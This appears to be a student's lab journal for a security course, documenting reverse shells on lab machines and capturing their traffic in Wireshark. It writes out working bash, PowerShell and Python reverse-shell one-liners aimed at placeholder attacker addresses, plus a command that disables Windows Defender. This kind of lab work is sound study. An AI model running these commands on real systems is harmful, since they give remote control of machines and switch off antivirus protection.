####  Traffic Analysis of bash reverse shell

##### Deliverable 1:Bash Reverse Shell on Linux

* Connected to SEC335 rocky w/ cyber.local creds. 
* Hosted `nc listener` on port 4449: `nc -nlvp 4449` on personal kali box
* THen on SEC335-rocky I used a native bash reverse shell that was provided to connect to the `nc` listener. Command:

`/bin/bash -i >& /dev/tcp/x.x.x.x/4449 0>&1` // replace x.x.x.x with kali's eth0 dhcp addr

* I could then interact with sec335 rocky via the `nc` session hosted on my kali box

To fulfill the deliverable I ran a wirehark scan via kali vm on eth0 then followed the TCP stream with the correct ip addresses. 

##### Deliverable 2: Test on Pippen
* Elevatted the Weevely php script that was bult in the last lab: 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/2f4ec2b7-01fd-41ee-816a-2842f980dc1a)

##### Deliverable 3: PowerShell Reverse shells: 

* Disable defender on windows host: `Set-MpPreference -DisableRealtimeMonitoring $true`

* I then connected to my kali box via remote chrome desktop through the winows machine
* On the Kali VM I hosted a `nc` listener
* Then I used an elevated command prompt to run: `powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`


##### Deliverable 4: Python3 reverse shell on rocky: 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/ce2903ad-8618-4f24-ab7c-a80bd16d6c2a)

Command used: `python -c 'import pty;import socket,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("Kali-IP",4449));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/bash")'` // Replace: `Kali-IP` w kali vm IP

[Source](https://gist.github.com/lucasgates/0c6330c582d0ccf52fad129d5e7e9de7)

##### Reflection/Sources:
This lab was probably one of the most of the semester! It was really informative to understand how someone remotely can execute commands remotely via a reverse shell. It was nice to see the different perspective with the WireShark captures (even in lab 8.1). This seems like a nice tool for threat actors but it as well seems to be easily detectable. 

* https://gist.github.com/lucasgates/0c6330c582d0ccf52fad129d5e7e9de7
* https://www.windowscentral.com/how-manage-microsoft-defender-antivirus-powershell-windows-10